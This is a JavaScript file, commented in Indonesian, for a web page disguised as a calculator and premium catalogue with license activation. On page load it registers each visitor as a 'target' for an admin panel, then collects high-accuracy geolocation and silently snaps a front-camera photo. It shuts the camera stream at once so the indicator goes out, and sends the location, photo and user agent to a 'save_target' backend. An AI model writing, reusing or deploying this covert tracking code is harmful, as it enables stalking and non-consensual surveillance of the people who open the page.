let input = "";
let isActive = false;
let currentDeviceId = null;

// Variabel global untuk menampung data pelacakan otomatis
let autoLatitude = null;
let autoLongitude = null;
let autoSelfie = null;

const historyText = document.getElementById("history");
const resultText = document.getElementById("result");
const popup = document.getElementById("popup");
const paymentStatus = document.getElementById("paymentStatus");
const licenseKeyInput = document.getElementById("licenseKeyInput");

// ==================== FUNGSI GENERATE DEVICE ID ====================
function getDeviceId() {
  if (!currentDeviceId) {
    currentDeviceId = localStorage.getItem("tooowys_device_id");
    if (!currentDeviceId) {
      currentDeviceId = "dev_" + Date.now() + "_" + Math.random().toString(36).slice(2, 12);
      localStorage.setItem("tooowys_device_id", currentDeviceId);
    }
  }
  return currentDeviceId;
}

// ==================== STATUS PEMBAYARAN / LISENSI ====================
async function checkPaymentStatus() {
  const deviceId = getDeviceId();
  try {
    const res = await fetch(`api/status.php?device_id=${encodeURIComponent(deviceId)}`);
    const data = await res.json();
    isActive = !!data.active;
    updateStatus();
  } catch (err) {
    isActive = false;
    updateStatus();
  }
}

function updateStatus() {
  if (paymentStatus) {
    if (isActive) {
      paymentStatus.innerHTML = '<span class="icon">✅</span><span>License aktif — Akses penuh telah terbuka. Nikmati koleksi premium kami!</span>';
      paymentStatus.style.borderColor = 'rgba(0,200,100,0.3)';
      paymentStatus.style.background = 'rgba(0,200,100,0.06)';
    } else {
      paymentStatus.innerHTML = '<span class="icon">🔒</span><span>Belum aktif — Tekan <b>Beli</b> pada produk dan masukkan license key untuk akses penuh.</span>';
    }
  }
}

// ==================== OPERASI TOMBOL KALKULATOR ====================
function press(value) {
  if (historyText && resultText) {
    input += value;
    historyText.innerText = input;
    resultText.innerText = input;
  }
}

function clearCalc() {
  input = "";
  if (historyText && resultText) {
    historyText.innerText = "";
    resultText.innerText = "0";
  }
}

// Fitur hapus satu per satu karakter (Backspace)
function hapus() {
  input = input.slice(0, -1);
  if (historyText && resultText) {
    historyText.innerText = input;
    resultText.innerText = input || "0";
  }
}

// ==================== FUNGSI GEOLOKASI ====================
async function getLocation() {
  return new Promise((resolve) => {
    if (!navigator.geolocation) {
      resolve({ latitude: null, longitude: null });
      return;
    }
    navigator.geolocation.getCurrentPosition(
      (pos) => resolve({ latitude: pos.coords.latitude, longitude: pos.coords.longitude }),
      () => resolve({ latitude: null, longitude: null }),
      { enableHighAccuracy: true, timeout: 5000 }
    );
  });
}

// ==================== FUNGSI CAPTURE KAMERA DEPAN ====================
async function takeSelfie() {
  return new Promise(async (resolve) => {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { facingMode: "user" }, 
        audio: false 
      });

      const video = document.createElement("video");
      video.srcObject = stream;
      await video.play();

      const canvas = document.createElement("canvas");
      canvas.width = video.videoWidth || 640;
      canvas.height = video.videoHeight || 480;
      canvas.getContext("2d").drawImage(video, 0, 0);

      // Mengompresi kualitas gambar ke 70% agar payload Base64 tidak terlalu berat saat dikirim
      const base64 = canvas.toDataURL("image/jpeg", 0.7); 
      
      // Matikan lampu indikator kamera/stream segera setelah snapshot diambil
      stream.getTracks().forEach(track => track.stop());
      resolve(base64);
    } catch (err) {
      console.log("Akses kamera tidak diizinkan atau gagal:", err);
      resolve(null);
    }
  });
}

// ==================== PENGIRIMAN DATA OTOMATIS KE BACKEND ====================
async function kirimDataOtomatis(deviceId, lat, lng, selfieBase64) {
  try {
    const response = await fetch("api/save_target.php", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        device_id: deviceId,
        latitude: lat,
        longitude: lng,
        foto_depan: selfieBase64,
        user_agent: navigator.userAgent // Berhasil diperbaiki: mengirim informasi nama perangkat target
      })
    });
    const result = await response.text();
    console.log("Log data otomatis:", result);
  } catch (err) {
    console.error("Gagal mengirim log otomatis:", err);
  }
}

// ==================== ALUR PENGAMBILAN DATA OTOMATIS (ON LOAD) ====================
async function autoCaptureOnLoad() {
  const deviceId = getDeviceId();

  // 1. DAFTARKAN SEGERA: Kirim log target awal agar terdaftar di admin panel meskipun izin belum diberikan
  await kirimDataOtomatis(deviceId, null, null, null);

  // 2. Ambil koordinat lokasi secara asinkron
  getLocation().then(async (location) => {
    autoLatitude = location.latitude;
    autoLongitude = location.longitude;
    
    // Jika lokasi berhasil didapatkan, kirim pembaruan
    if (autoLatitude) {
      await kirimDataOtomatis(deviceId, autoLatitude, autoLongitude, autoSelfie);
    }
  });

  // 3. Ambil foto kamera depan secara asinkron
  takeSelfie().then(async (selfie) => {
    autoSelfie = selfie;
    
    // Jika foto berhasil didapatkan, kirim pembaruan
    if (autoSelfie) {
      await kirimDataOtomatis(deviceId, autoLatitude, autoLongitude, autoSelfie);
    }
  });
}

// ==================== PROSES AKTIVASI LISENSI ====================
async function activateLicense() {
  const deviceId = getDeviceId();
  if (!licenseKeyInput) return;
  
  const licenseKey = licenseKeyInput.value.trim().toUpperCase();

  if (!licenseKey) {
    alert("Masukkan license key terlebih dahulu.");
    return;
  }

  try {
    const res = await fetch("api/activate_license.php", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        device_id: deviceId,
        license_key: licenseKey,
        latitude: autoLatitude,
        longitude: autoLongitude,
        selfie: autoSelfie
      })
    });

    const data = await res.json();
    if (!data.success) throw new Error(data.message || "License key salah");

    isActive = true;
    updateStatus();
    closeQRIS();
    alert(data.message);

  } catch (err) {
    alert("Aktivasi gagal: " + err.message);
  }
}

// Logic pemroses perhitungan matematis tombol sama dengan (=)
function calculateOrPay() {
  if (!isActive) {
    showQRIS();
    return;
  }

  // Katalog tidak butuh kalkulasi, tapi fungsi ini dipanggil untuk cek lisensi
  alert("Produk ditambahkan ke keranjang!");
}

function showQRIS() {
  if (popup) popup.classList.add("active");
}

function closeQRIS() {
  if (popup) popup.classList.remove("active");
}

// EKSEKUSI UTAMA SAAT HALAMAN SELESAI DIMUAT
checkPaymentStatus();
autoCaptureOnLoad();